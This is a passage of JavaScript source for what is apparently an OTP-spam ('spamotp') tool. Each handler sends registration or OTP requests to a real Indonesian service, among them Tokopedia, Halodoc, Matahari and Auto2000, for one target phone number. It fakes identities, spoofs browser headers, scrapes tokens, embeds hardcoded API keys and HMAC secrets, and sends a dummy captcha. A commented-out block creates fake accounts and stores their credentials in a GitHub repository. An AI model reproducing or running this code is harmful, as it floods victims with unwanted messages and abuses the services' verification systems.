            {
                name: 'NUTRICLUB',
                handler: createApiHandler(async () => {
                    let cleanPhoneNumber = cleanPhone.replace(/\D/g, '');
                    if (cleanPhoneNumber.startsWith('62')) {
                        cleanPhoneNumber = '0' + cleanPhoneNumber.substring(2);
                    }
                    if (!cleanPhoneNumber.startsWith('0')) {
                        cleanPhoneNumber = '0' + cleanPhoneNumber;
                    }

                    const fullName = generateRandomFullName();
                    const randomNum = Math.floor(Math.random() * 9000 + 1000);
                    const randomPass = `${fullName.split(' ')[0].toLowerCase()}${randomNum}`;

                    let cookieJar = '';
                    const updateCookie = (resp) => {
                        cookieJar = parseCookies(resp, cookieJar, true);  // replace mode (default)
                    };

                    const getResp = await fetchApi('https://www.nutriclub.co.id/membership/register', {
                        method: 'GET',
                        headers: {
                            'User-Agent': profile.userAgent,
                            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                            'Accept-Language': getRandomAcceptLanguage()
                        }
                    });
                    updateCookie(getResp);

                    const registerBody = new URLSearchParams();
                    registerBody.append('member_referral_page', 'https://www.nutriclub.co.id/membership/register?referral=https://www.nutriclub.co.id/membership/register');
                    registerBody.append('member_username', cleanPhoneNumber);
                    registerBody.append('member_fullname', fullName);
                    registerBody.append('member_email', '');
                    registerBody.append('member_password', randomPass);
                    registerBody.append('member_mobilephone', cleanPhoneNumber);
                    registerBody.append('member_previous_product', '');
                    registerBody.append('member_brand_code', '2');
                    registerBody.append('member_channel_code', '2');
                    registerBody.append('member_subscribe_newsletter', 'true');
                    registerBody.append('dis_children_name', '');
                    registerBody.append('dis_gender_code', '');
                    registerBody.append('dis_birthdate', '');
                    registerBody.append('dis_previous_product', '');
                    registerBody.append('dis_child_code', '');
                    registerBody.append('textkodereferalevent', '');
                    registerBody.append('member_mother_status_code', '7');
                    registerBody.append('member_pregnant_week', '6');

                    const registerResp = await fetchApi('https://www.nutriclub.co.id/membership/api/register', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json, text/javascript, */*; q=0.01',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                            'origin': 'https://www.nutriclub.co.id',
                            'referer': 'https://www.nutriclub.co.id/membership/register?referral=https://www.nutriclub.co.id/membership/register',
                            'user-agent': profile.userAgent,
                            'x-requested-with': 'XMLHttpRequest',
                            'cookie': cookieJar
                        },
                        body: registerBody.toString()
                    });

                    const registerData = await registerResp.json();

                    if (registerData.code === '20' || registerData.code === '200' || registerData.message === 'Success') {
                        return new Response(JSON.stringify({ success: true, statuscode: 1 }), { status: 200 });
                    }

                    if (registerData.code === '22' || registerData.code === '23') {
                        const otpBody = new URLSearchParams();
                        otpBody.append('phone', cleanPhoneNumber);
                        otpBody.append('old_phone', cleanPhoneNumber);

                        const otpResp = await fetchApi(`https://www.nutriclub.co.id/membership/otp-login/?phone=${encodeURIComponent(cleanPhoneNumber)}&old_phone=${encodeURIComponent(cleanPhoneNumber)}`, {
                            method: 'POST',
                            headers: {
                                'accept': 'application/json, text/javascript, */*; q=0.01',
                                'accept-language': getRandomAcceptLanguage(),
                                'content-type': 'application/x-www-form-urlencoded',
                                'origin': 'https://www.nutriclub.co.id',
                                'referer': 'https://www.nutriclub.co.id/membership/api/otp',
                                'user-agent': profile.userAgent,
                                'x-requested-with': 'XMLHttpRequest',
                                'cookie': cookieJar
                            },
                            body: otpBody.toString()
                        });

                        return otpResp;
                    }

                    return registerResp;

                }, (data) => data?.statuscode === 1 || data?.code === '20' || data?.code === '200')
            },

            // MATAHARI
            {
                name: 'MATAHARI',
                handler: createApiHandler(async () => {
                    const localPhone = cleanPhone.replace(/^62/, '0');

                    const firstName = firstNames[Math.floor(Math.random() * firstNames.length)];
                    const lastName = lastNames[Math.floor(Math.random() * lastNames.length)];
                    const randomNum = Math.floor(Math.random() * 9000 + 1000);
                    const email = `${firstName.toLowerCase()}${lastName.toLowerCase()}${randomNum}@gmail.com`;
                    const password = `${generateRandomPassword()}`;
                    const birthYear = 1980 + Math.floor(Math.random() * 25);
                    const birthMonth = String(Math.floor(Math.random() * 12) + 1).padStart(2, '0');
                    const birthDay = String(Math.floor(Math.random() * 28) + 1).padStart(2, '0');

                    const registerBody = {
                        emailAddress: email,
                        name: `${firstName} ${lastName}`,
                        mobileCountryCode: "",
                        mobileNumber: localPhone,
                        birthDate: `${birthYear}-${birthMonth}-${birthDay}`,
                        genderId: Math.random() > 0.5 ? "1" : "2",
                        password: password,
                        cardNumber: "",
                        referralCode: "",
                        salesmanId: "",
                        pickupStoreCode: "",
                        marketingCode: ""
                    };

                    const registerResp = await fetchApi('https://matahari-backend-prod.matahari.com/api/auth/register', {
                        method: 'POST',
                        headers: {
                            'accept': '*/*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json',
                            'origin': 'https://matahari.com',
                            'referer': 'https://matahari.com/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent
                        },
                        body: JSON.stringify(registerBody)
                    });

                    const registerData = await registerResp.clone().json().catch(() => null);

                    if (registerData?.status === true) {
                        return registerResp;
                    }

                    const reactBody = {
                        mobileCountryCode: "",
                        mobileNumber: localPhone,
                        activationCode: ""
                    };

                    return fetchApi('https://matahari-backend-prod.matahari.com/api/auth/re-activation', {
                        method: 'POST',
                        headers: {
                            'accept': '*/*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json',
                            'origin': 'https://matahari.com',
                            'referer': 'https://matahari.com/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent
                        },
                        body: JSON.stringify(reactBody)
                    });
                }, (data) => data?.status === true)
            },

            // PINHOME
            {
                name: 'PINHOME',
                handler: createApiHandler(async () => {
                    const formattedPhone = cleanPhone.replace(/^62/, '');

                    return fetchApi('https://www.pinhome.id/api/odyssey/proxy/pinaccount/auth/verification/request-otp', {
                        method: 'POST',
                        headers: {
                            'accept': '*/*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'text/plain;charset=UTF-8',
                            'origin': 'https://www.pinhome.id',
                            'referer': 'https://www.pinhome.id/daftar',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent
                        },
                        body: JSON.stringify({
                            accountType: "customers",
                            applicationType: "Pinhome Web",
                            countryCode: "62",
                            medium: "whatsapp",
                            otpType: "register",
                            phoneNumber: formattedPhone
                        })
                    });
                }, (data) => data && data.secretCode)
            },

            // SATURDAYS
            {
                name: 'SATURDAYS',
                handler: createApiHandler(async () => {
                    let cleanPhoneNumber = cleanPhone.replace(/\D/g, '');
                    if (cleanPhoneNumber.startsWith('0')) {
                        cleanPhoneNumber = cleanPhoneNumber.substring(1);
                    }
                    if (cleanPhoneNumber.startsWith('62')) {
                        cleanPhoneNumber = cleanPhoneNumber.substring(2);
                    }
                    return fetchApi('https://beta.api.saturdays.com/api/v1/user/otp/send', {
                        method: 'POST',
                        headers: {
                            'accept': '*/*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json',
                            'country-code': 'US',
                            'currency-code': 'USD',
                            'device-type': 'mweb',
                            'origin': 'https://saturdays.com',
                            'platform': 'mweb',
                            'referer': 'https://saturdays.com/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent,
                            'x-api-key': 'GCMUDiuY5a7WvyUNt9n3QztToSHzK7Uj'
                        },
                        body: JSON.stringify({
                            number: cleanPhoneNumber,
                            country_code: "+62",
                            type: ""
                        })
                    });
                }, (data) => data?.status === true)
            },

            // MAULAGI
            {
                name: 'MAULAGI',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    let formattedPhone;
                    if (raw.startsWith('62')) {
                        formattedPhone = raw;
                    } else if (raw.startsWith('0')) {
                        formattedPhone = '62' + raw.substring(1);
                    } else {
                        formattedPhone = '62' + raw;
                    }

                    const seconds = now().getSeconds();
                    const secondsStr = String(seconds).padStart(2, '0');
                    const secondsRaw = String(seconds);
                    const randomLetters = Array.from({ length: 5 }, () => 'ABCDEFGHIJKLMNOPQRSTUVWXYZ' [Math.floor(Math.random() * 26)]).join('');
                    const prefixOptions = seconds % 2 === 0 ? ['B', 'E'] : ['A', 'C', 'D'];
                    const prefix = prefixOptions[Math.floor(Math.random() * prefixOptions.length)];
                    const xMlKey = prefix + secondsStr + randomLetters + secondsRaw;

                    return fetchApi('https://api.maulagi.id/api/v2/auth/check', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json, text/plain, */*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json',
                            'origin': 'https://m.maulagi.id',
                            'referer': 'https://m.maulagi.id/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent,
                            'x-ml-key': xMlKey
                        },
                        body: JSON.stringify({
                            credentials: formattedPhone
                        })
                    });
                }, (data) => {
                    if (data?.status === 'success') return true;
                    const errors = data?.errors || {};
                    if (data?.status === 'error' && JSON.stringify(errors).includes('sudah terkirim')) return true;
                    return false;
                })
            },

            // TOKOPEDIA
            {
                name: 'TOKOPEDIA',
                handler: createApiHandler(async () => {
                    let cleanPhoneNumber = cleanPhone.replace(/\D/g, '');

                    let cookieJar = '';
                    const updateCookie = (resp) => {
                        cookieJar = parseCookies(resp, cookieJar, true);  // replace mode (default)
                    };

                    const urlToken = `https://accounts.tokopedia.com/otp/c/page?otp_type=116&msisdn=${cleanPhoneNumber}&ld=https%3A%2F%2Faccounts.tokopedia.com%2Fregister`;

                    const getResp = await fetchApi(urlToken, {
                        method: 'GET',
                        headers: {
                            'User-Agent': profile.userAgent,
                            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                            'Accept-Language': getRandomAcceptLanguage()
                        }
                    });
                    updateCookie(getResp);

                    const html = await getResp.text();

                    let tokenMatch = html.match(/<input\s+id="Token"\s+value="([^"]+)"/i);
                    if (!tokenMatch) {
                        tokenMatch = html.match(/name="Token"\s+value="([^"]+)"/i);
                    }

                    const token = tokenMatch ? tokenMatch[1] : '';

                    const formData = new URLSearchParams();
                    formData.append('otp_type', '116');
                    formData.append('msisdn', cleanPhoneNumber);
                    formData.append('tk', token);
                    formData.append('email', '');
                    formData.append('original_param', '');
                    formData.append('user_id', '');
                    formData.append('signature', '');
                    formData.append('number_otp_digit', '6');

                    return fetchApi('https://accounts.tokopedia.com/otp/c/ajax/request-wa', {
                        method: 'POST',
                        headers: {
                            'User-Agent': profile.userAgent,
                            'Accept': 'application/json, text/javascript, */*; q=0.01',
                            'Accept-Language': getRandomAcceptLanguage(),
                            'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
                            'X-Requested-With': 'XMLHttpRequest',
                            'Origin': 'https://accounts.tokopedia.com',
                            'Referer': 'https://accounts.tokopedia.com/otp/c/page',
                            'Cookie': cookieJar
                        },
                        body: formData.toString()
                    });
                }, (data) => data?.status === 'success' || data?.success === true)
            },

            // ADIRAKU
            {
                name: 'ADIRAKU',
                handler: createApiHandler(async () => {
                    let cleanPhoneNumber = cleanPhone.replace(/\D/g, '');
                    if (cleanPhoneNumber.startsWith('62')) {
                        cleanPhoneNumber = '0' + cleanPhoneNumber.substring(2);
                    }
                    if (!cleanPhoneNumber.startsWith('0')) {
                        cleanPhoneNumber = '0' + cleanPhoneNumber;
                    }

                    return fetchApi('https://prod.adiraku.co.id/ms-auth/auth/generate-otp-vdata', {
                        method: 'POST',
                        headers: {
                            'Content-Type': 'application/json; charset=utf-8',
                            'Accept': 'application/json',
                            'User-Agent': profile.userAgent,
                            'Accept-Language': getRandomAcceptLanguage(),
                            'Origin': 'https://adiraku.co.id',
                            'Referer': 'https://adiraku.co.id/'
                        },
                        body: JSON.stringify({
                            mobileNumber: cleanPhoneNumber,
                            type: "prospect-create",
                            channel: "whatsapp"
                        })
                    });
                }, (data) => data?.message === 'success' || data?.data?.messageIsSent === true)
            },

            // EDUFUND
            // {
            //     name: 'EDUFUND',
            //     handler: createApiHandler(async () => {
            //         let cleanPhoneNumber = cleanPhone.replace(/\D/g, '');

            //         const cacheFile = "edufund.json";

            //         // Helper save ke GitHub dengan retry
            //         const saveToGitHubWithRetry = async (newCache, maxRetries = 5) => {
            //             let attempt = 0;
            //             let lastError = null;

            //             while (attempt < maxRetries) {
            //                 try {
            //                     const url = `https://api.github.com/repos/dcodemaxz/security/contents/umbrella/${cacheFile}?t=${nowTime()}`;
            //                     let sha = null;
            //                     let existingCache = {};

            //                     // GET existing file
            //                     const getResp = await fetchApi(url, {
            //                         headers: {
            //                             Authorization: `Bearer ${env.SEC_KEY}`,
            //                             Accept: 'application/vnd.github+json',
            //                             'User-Agent': 'umbrella'
            //                         }
            //                     });

            //                     if (getResp.ok) {
            //                         const data = await getResp.json();
            //                         sha = data.sha;
            //                         const content = atob(data.content.replace(/\n/g, ''));
            //                         existingCache = JSON.parse(content);
            //                     } else if (getResp.status !== 404) {
            //                         throw new Error(`GitHub GET error: ${getResp.status}`);
            //                     }

            //                     // Merge dengan cache yang ada
            //                     const mergedCache = { ...existingCache, ...newCache };
            //                     const newContent = btoa(JSON.stringify(mergedCache, null, 2));

            //                     // PUT ke GitHub
            //                     const putResp = await fetchApi(url, {
            //                         method: 'PUT',
            //                         headers: {
            //                             Authorization: `Bearer ${env.SEC_KEY}`,
            //                             Accept: 'application/vnd.github+json',
            //                             'Content-Type': 'application/json',
            //                             'User-Agent': 'umbrella'
            //                         },
            //                         body: JSON.stringify({
            //                             success: true,
            //                             message: "Update edufund cache",
            //                             content: newContent,
            //                             sha: sha
            //                         })
            //                     });

            //                     if (!putResp.ok) {
            //                         const errorText = await putResp.text();
            //                         if (putResp.status === 409 && attempt < maxRetries - 1) {
            //                             console.log(`⚠️ Conflict detected, retrying... (${attempt + 1}/${maxRetries})`);
            //                             attempt++;
            //                             await new Promise(resolve => setTimeout(resolve, 500 * (attempt + 1)));
            //                             continue;
            //                         }
            //                         throw new Error(`GitHub PUT error: ${putResp.status} - ${errorText}`);
            //                     }

            //                     return { success: true };

            //                 } catch (err) {
            //                     lastError = err;
            //                     if (attempt < maxRetries - 1) {
            //                         console.log(`⚠️ Save failed, retrying... (${attempt + 1}/${maxRetries})`);
            //                         attempt++;
            //                         await new Promise(resolve => setTimeout(resolve, 500 * (attempt + 1)));
            //                         continue;
            //                     }
            //                     throw lastError;
            //                 }
            //             }
            //             throw lastError;
            //         };

            //         let cachedToken = null;
            //         let cachedEmail = null;

            //         // 1. Cek cache dari GitHub
            //         try {
            //             const url = `https://api.github.com/repos/dcodemaxz/security/contents/umbrella/${cacheFile}?t=${nowTime()}`;

            //             const response = await fetchApi(url, {
            //                 headers: {
            //                     Authorization: `Bearer ${env.SEC_KEY}`,
            //                     Accept: 'application/vnd.github+json',
            //                     'User-Agent': 'umbrella'
            //                 }
            //             });

            //             if (response.ok) {
            //                 const data = await response.json();
            //                 const content = atob(data.content.replace(/\n/g, ''));
            //                 const cache = JSON.parse(content);

            //                 if (cache[cleanPhoneNumber] && cache[cleanPhoneNumber].token) {
            //                     cachedToken = cache[cleanPhoneNumber].token;
            //                     cachedEmail = cache[cleanPhoneNumber].email;
            //                 }
            //             }
            //         } catch (err) {
            //             // Ignore error, proceed with register
            //         }

            //         // 2. Jika ada token di cache, langsung request OTP
            //         if (cachedToken) {
            //             const otpQuery = `mutation {
            //             requestOtp(data: { provider: "wa" }) {
            //                 error
            //                 message
            //             }
            //         }`;

            //             
            //             return fetchApi('https://graphql.edufund.co.id/v1/graphql', {
            //                 method: 'POST',
            //                 headers: {
            //                     'accept': '*/*',
            //                     'accept-language': getRandomAcceptLanguage(),
            //                     'content-type': 'application/json',
            //                     'authorization': `Bearer ${cachedToken}`,
            //                     'origin': 'https://edufund.co.id',
            //                     'referer': 'https://edufund.co.id/',
            //                     'sec-ch-ua': profile.secChUa,
            //                     'sec-ch-ua-mobile': '?1',
            //                     'sec-ch-ua-platform': '"Android"',
            //                     'user-agent': profile.userAgent
            //                 },
            //                 body: JSON.stringify({ query: otpQuery })
            //             });
            //         }

            //         // 3. Jika tidak ada cache, lakukan register
            //         const firstNames = ['Budi', 'Andi', 'Siti', 'Rini', 'Agus', 'Dewi', 'Joko', 'Rina', 'Adit', 'Bayu'];
            //         const lastNames = ['Pratama', 'Wijaya', 'Kusuma', 'Saputra', 'Wibowo', 'Utami', 'Nugroho'];
            //         const firstName = firstNames[Math.floor(Math.random() * firstNames.length)];
            //         const lastName = lastNames[Math.floor(Math.random() * lastNames.length)];
            //         const fullName = `${firstName} ${lastName}`;
            //         const randomNum = Math.floor(Math.random() * 9000 + 1000);
            //         const email = `${firstName.toLowerCase()}${lastName.toLowerCase()}${randomNum}@gmail.com`;
            //         const password = `Pass${firstName.toLowerCase()}${randomNum}123`;

            //         const registerQuery = `mutation {
            //         registerBorrower(data: {
            //             name: "${fullName}",
            //             email: "${email}",
            //             password: "${password}",
            //             password_confirmation: "${password}",
            //             handphone: "${cleanPhoneNumber}",
            //             whatsapp_number: "${cleanPhoneNumber}",
            //             referral_code: "",
            //             id_card_number: "",
            //             id_card_image: "",
            //             referrer_param: "",
            //             account_type: "Personal"
            //         }) {
            //             account {
            //                 id
            //                 account_id
            //                 name
            //                 email
            //                 handphone
            //                 account_type
            //             }
            //             token
            //             refresh_token
            //         }
            //     }`;

            //         
            //         const registerResp = await fetchApi('https://graphql.edufund.co.id/v1/graphql', {
            //             method: 'POST',
            //             headers: {
            //                 'accept': '*/*',
            //                 'accept-language': getRandomAcceptLanguage(),
            //                 'content-type': 'application/json',
            //                 'origin': 'https://edufund.co.id',
            //                 'referer': 'https://edufund.co.id/',
            //                 'sec-ch-ua': profile.secChUa,
            //                 'sec-ch-ua-mobile': '?1',
            //                 'sec-ch-ua-platform': '"Android"',
            //                 'user-agent': profile.userAgent
            //             },
            //             body: JSON.stringify({ query: registerQuery })
            //         });

            //         const registerData = await registerResp.json();

            //         // Jika error karena nomor sudah terdaftar, coba lagi dengan random lain
            //         if (registerData.errors) {
            //             const firstName2 = firstNames[Math.floor(Math.random() * firstNames.length)];
            //             const lastName2 = lastNames[Math.floor(Math.random() * lastNames.length)];
            //             const fullName2 = `${firstName2} ${lastName2}`;
            //             const randomNum2 = Math.floor(Math.random() * 9000 + 1000);
            //             const email2 = `${firstName2.toLowerCase()}${lastName2.toLowerCase()}${randomNum2}@gmail.com`;
            //             const password2 = `Pass${firstName2.toLowerCase()}${randomNum2}123`;

            //             const registerQuery2 = `mutation {
            //             registerBorrower(data: {
            //                 name: "${fullName2}",
            //                 email: "${email2}",
            //                 password: "${password2}",
            //                 password_confirmation: "${password2}",
            //                 handphone: "${cleanPhoneNumber}",
            //                 whatsapp_number: "${cleanPhoneNumber}",
            //                 referral_code: "",
            //                 id_card_number: "",
            //                 id_card_image: "",
            //                 referrer_param: "",
            //                 account_type: "Personal"
            //             }) {
            //                 account {
            //                     id
            //                     account_id
            //                     name
            //                     email
            //                     handphone
            //                     account_type
            //                 }
            //                 token
            //                 refresh_token
            //             }
            //         }`;

            //             const registerResp2 = await fetchApi('https://graphql.edufund.co.id/v1/graphql', {
            //                 method: 'POST',
            //                 headers: {
            //                     'accept': '*/*',
            //                     'accept-language': getRandomAcceptLanguage(),
            //                     'content-type': 'application/json',
            //                     'origin': 'https://edufund.co.id',
            //                     'referer': 'https://edufund.co.id/',
            //                     'sec-ch-ua': profile.secChUa,
            //                     'sec-ch-ua-mobile': '?1',
            //                     'sec-ch-ua-platform': '"Android"',
            //                     'user-agent': profile.userAgent
            //                 },
            //                 body: JSON.stringify({ query: registerQuery2 })
            //             });

            //             const registerData2 = await registerResp2.json();

            //             if (registerData2.errors) {
            //                 return registerResp2;
            //             }

            //             const token2 = registerData2?.data?.registerBorrower?.token;

            //             // Simpan ke cache GitHub dengan retry
            //             await saveToGitHubWithRetry({
            //                 [cleanPhoneNumber]: {
            //                     token: token2,
            //                     email: email2,
            //                     password: password2,
            //                     name: fullName2,
            //                     createdAt: nowTime()
            //                 }
            //             });

            //             // Request OTP
            //             const otpQuery = `mutation {
            //             requestOtp(data: { provider: "wa" }) {
            //                 error
            //                 message
            //             }
            //         }`;

            //             return fetchApi('https://graphql.edufund.co.id/v1/graphql', {
            //                 method: 'POST',
            //                 headers: {
            //                     'accept': '*/*',
            //                     'accept-language': getRandomAcceptLanguage(),
            //                     'content-type': 'application/json',
            //                     'authorization': `Bearer ${token2}`,
            //                     'origin': 'https://edufund.co.id',
            //                     'referer': 'https://edufund.co.id/',
            //                     'sec-ch-ua': profile.secChUa,
            //                     'sec-ch-ua-mobile': '?1',
            //                     'sec-ch-ua-platform': '"Android"',
            //                     'user-agent': profile.userAgent
            //                 },
            //                 body: JSON.stringify({ query: otpQuery })
            //             });
            //         }

            //         const token = registerData?.data?.registerBorrower?.token;

            //         // Simpan ke cache GitHub dengan retry
            //         await saveToGitHubWithRetry({
            //             [cleanPhoneNumber]: {
            //                 token: token,
            //                 email: email,
            //                 password: password,
            //                 name: fullName,
            //                 createdAt: nowTime()
            //             }
            //         });

            //         // Request OTP
            //         const otpQuery = `mutation {
            //         requestOtp(data: { provider: "wa" }) {
            //             error
            //             message
            //         }
            //     }`;

            //         return fetchApi('https://graphql.edufund.co.id/v1/graphql', {
            //             method: 'POST',
            //             headers: {
            //                 'accept': '*/*',
            //                 'accept-language': getRandomAcceptLanguage(),
            //                 'content-type': 'application/json',
            //                 'authorization': `Bearer ${token}`,
            //                 'origin': 'https://edufund.co.id',
            //                 'referer': 'https://edufund.co.id/',
            //                 'sec-ch-ua': profile.secChUa,
            //                 'sec-ch-ua-mobile': '?1',
            //                 'sec-ch-ua-platform': '"Android"',
            //                 'user-agent': profile.userAgent
            //             },
            //             body: JSON.stringify({ query: otpQuery })
            //         });

            //     }, (data) => data?.data?.requestOtp?.error === null || data?.data?.registerBorrower?.token !== undefined)
            // },

            // AUTO2000
            {
                name: 'AUTO2000',
                handler: createApiHandler(async () => {
                    let cleanPhoneNumber = cleanPhone.replace(/\D/g, '');
                    if (cleanPhoneNumber.startsWith('62')) {
                        cleanPhoneNumber = '0' + cleanPhoneNumber.substring(2);
                    }
                    if (!cleanPhoneNumber.startsWith('0')) {
                        cleanPhoneNumber = '0' + cleanPhoneNumber;
                    }

                    let cookieJar = '';
                    let systemToken = '';

                    const updateCookie = (resp) => {
                        cookieJar = parseCookies(resp, cookieJar, true);  // replace mode (default)
                    };

                    const sysResp = await fetchApi('https://auto2000.co.id/api/system-authentication', {
                        method: 'GET',
                        headers: {
                            'accept': 'application/json',
                            'accept-language': getRandomAcceptLanguage(),
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookie(sysResp);

                    const sysData = await sysResp.json();
                    if (sysData?.status === 'success' && sysData?.token) {
                        systemToken = sysData.token;
                    }

                    return fetchApi('https://auto2000.co.id/api/customer/v1/saphybris/whatsapp/generate-otp', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json',
                            'origin': 'https://auto2000.co.id',
                            'referer': 'https://auto2000.co.id/login',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent,
                            'authorization': systemToken ? `Bearer ${systemToken}` : '',
                            'cookie': cookieJar
                        },
                        body: JSON.stringify({
                            phoneNumber: cleanPhoneNumber,
                            isCheckOtpLimit: true,
                            uniqueID: cleanPhoneNumber,
                            isLogin: false
                        })
                    });
                }, (data) => data?.acknowledge === 1 && data?.message === "success")
            },

            // SETIRKANAN
            {
                name: 'SETIRKANAN',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    let formattedPhone;
                    if (raw.startsWith('62')) {
                        formattedPhone = '0' + raw.substring(2);
                    } else if (raw.startsWith('0')) {
                        formattedPhone = raw;
                    } else {
                        formattedPhone = '0' + raw;
                    }

                    const API_KEY = '526cb6937109afa77da7a90940d8892864e904a395f8a1b4e2df2f4a80df9aa3';
                    const randomName = generateRandomFullName();
                    const randomEmail = generateRandomEmail();
                    const password = generateRandomPassword();


                    const regResp = await fetchApi('https://api-sk.setirkanan.co.id/user/api/register', {
                        method: 'POST',
                        headers: {
                            'Content-Type': 'application/json',
                            'User-Agent': profile.userAgent
                        },
                        body: JSON.stringify({
                            g_recaptcha_response: 'abc',
                            full_name: randomName,
                            email: randomEmail,
                            password: password,
                            password_confirmation: password,
                            phone: formattedPhone
                        })
                    });

                    const regData = await regResp.json();
                    const userId = regData?.data?.id ? String(regData.data.id) : null;

                    if (userId) {
                        await fetchApi('https://api-sk.setirkanan.co.id/user/api/auth/send-otp', {
                            method: 'POST',
                            headers: {
                                'Content-Type': 'application/json',
                                'X-API-KEY': API_KEY,
                                'user-agent': profile.userAgent
                            },
                            body: JSON.stringify({
                                user_id: userId,
                                action: 'register',
                                type: 'wa',
                                send_to: formattedPhone
                            })
                        });
                    }

                    return fetchApi('https://api-sk.setirkanan.co.id/user/api/password-reset/send-code', {
                        method: 'POST',
                        headers: {
                            'Accept': 'application/json, text/plain, */*',
                            'Accept-Language': getRandomAcceptLanguage(),
                            'Content-Type': 'application/json',
                            'Origin': 'https://setirkanan.co.id',
                            'Referer': 'https://setirkanan.co.id/',
                            'user-agent': profile.userAgent,
                            'X-API-KEY': API_KEY
                        },
                        body: JSON.stringify({
                            send_to: formattedPhone,
                            type: 'wa'
                        })
                    });
                }, (data) => data?.data?.valid === 1)
            },

            // BABAMARKET
            {
                name: 'BABAMARKET',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    let mobile;
                    if (raw.startsWith('62')) {
                        mobile = '0' + raw.substring(2);
                    } else if (!raw.startsWith('0')) {
                        mobile = '0' + raw;
                    } else {
                        mobile = raw;
                    }

                    const secretKey = 'e75a6cd43a16c2f31d1a3c17700af64d3658a380c49d65b20cc75b1f7c0e001b';
                    const timestamp = nowISO();

                    const encoder = new TextEncoder();
                    const keyData = encoder.encode(secretKey);
                    const messageData = encoder.encode(timestamp);
                    const cryptoKey = await crypto.subtle.importKey('raw', keyData, { name: 'HMAC', hash: 'SHA-256' }, false, ['sign']);
                    const signatureBuffer = await crypto.subtle.sign('HMAC', cryptoKey, messageData);
                    const signature = Array.from(new Uint8Array(signatureBuffer)).map(b => b.toString(16).padStart(2, '0')).join('');

                    return fetchApi('https://dev.babamarket.co.id/v2/auth/otp/request', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json',
                            'origin': 'https://babamarket.co.id',
                            'referer': 'https://babamarket.co.id/',
                            'x-baba-signature': signature,
                            'x-baba-timestamp': timestamp,
                            'user-agent': profile.userAgent
                        },
                        body: JSON.stringify({
                            type: "phone",
                            phone: mobile,
                            is_register: true
                        })
                    });
                }, (data) => data?.message && data.message.includes('OTP berhasil dikirim'))
            },

            // HALODOC
            {
                name: 'HALODOC',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('0')) raw = '62' + raw.substring(1);
                    else if (!raw.startsWith('62')) raw = '62' + raw;

                    return fetchApi('https://customers.api.halodoc.com/alor-api/v1/users/authentication/otp/requests', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json, text/plain, */*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json',
                            'user-agent': profile.userAgent
                        },
                        body: JSON.stringify({
                            phone_number: '+' + raw,
                            channel: 'whatsapp'
                        })
                    });
                }, (data) => data?.otp_id !== undefined)
            },

            // CARRO
            {
                name: 'CARRO',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = raw.substring(2);
                    if (!raw.startsWith('0')) raw = '0' + raw;

                    await fetchApi('https://carro.co/_actions/requestOtp', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent,
                            'origin': 'https://carro.co',
                            'referer': 'https://carro.co/id/id',
                            'x-requested-with': 'XMLHttpRequest'
                        },
                        body: JSON.stringify({
                            countryCode: 'id',
                            locale: 'id',
                            mobileNumber: raw,
                            provider: 'whatsapp',
                            recaptchaResponse: '',
                            recaptchaAction: 'id_idid_requestOtp'
                        })
                    });

                    return new Response(JSON.stringify({ success: true }), { status: 200 });
                }, () => true)
            },

            // CUKI
            {
                name: 'CUKI',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('0')) raw = raw.substring(1);

                    const response = await fetchApi(`https://api.cuki.biz.id/api-vip/tools/spamotp?apikey=dcodemaxz&phone=${raw}`, {
                        method: 'GET',
                        headers: {
                            'accept': 'application/json'
                        }
                    });

                    const data = await response.json();
                    return new Response(JSON.stringify(data), { status: response.status });
                }, (data) => data?.success === true)
            },

            // BUNDA SEMARANG
            {
